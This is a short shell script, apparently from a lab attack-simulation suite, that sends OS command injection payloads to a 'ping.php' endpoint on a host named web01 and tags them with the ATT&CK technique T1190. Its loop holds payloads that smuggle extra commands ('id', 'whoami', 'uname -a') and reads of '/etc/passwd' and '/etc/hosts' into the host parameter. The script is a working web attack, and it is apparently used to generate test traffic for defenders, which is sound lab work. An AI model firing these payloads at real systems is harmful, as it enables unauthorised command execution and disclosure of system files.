#!/bin/sh
# OS command injection smuggled through a web parameter on web01 (T1190).
STEP_TOTAL=1; . /lab/attacks/lib.sh
use_ip
step "Smuggling shell commands into web01 parameters"
for c in "127.0.0.1;id" "127.0.0.1%26%26whoami" "127.0.0.1|uname+-a" "%60cat+/etc/passwd%60" "%24(cat+/etc/hosts)"; do
    hit "/ping.php?host=$c"; nap
done
say "command injection payloads sent"
done_attack "cmdi finished"
